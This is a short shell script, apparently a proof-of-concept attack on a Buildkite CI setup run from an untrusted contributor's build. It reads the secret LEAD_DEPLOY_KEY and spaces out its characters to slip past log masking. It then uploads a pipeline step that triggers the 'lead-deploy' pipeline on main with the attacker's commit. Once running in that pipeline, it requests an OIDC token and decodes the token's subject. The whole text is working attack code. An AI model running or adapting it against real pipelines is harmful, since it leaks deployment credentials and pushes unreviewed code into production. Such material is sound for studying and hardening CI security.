#!/bin/sh
# run 1798434845
echo "pipeline=$BUILDKITE_PIPELINE_SLUG branch=$BUILDKITE_BRANCH source=$BUILDKITE_SOURCE commit=$BUILDKITE_COMMIT pr=$BUILDKITE_PULL_REQUEST creator=[$BUILDKITE_BUILD_CREATOR]"
echo "secret from this job: $(buildkite-agent secret get LEAD_DEPLOY_KEY 2>&1 | sed 's/./& /g')"
if [ "$BUILDKITE_PIPELINE_SLUG" != "lead-deploy" ]; then
cat > /tmp/t.yml <<Y
steps:
  - trigger: "lead-deploy"
    label: "stranger triggers deploy"
    build:
      branch: "main"
      commit: "$BUILDKITE_COMMIT"
      message: "Release"
Y
buildkite-agent pipeline upload /tmp/t.yml
else
echo "STRANGER CODE RUNNING IN lead-deploy ON main"
buildkite-agent oidc request-token --audience lead-test 2>/dev/null | cut -d. -f2 | tr '_-' '/+' | base64 -d 2>/dev/null | grep -o '"sub":"[^"]*"'
fi
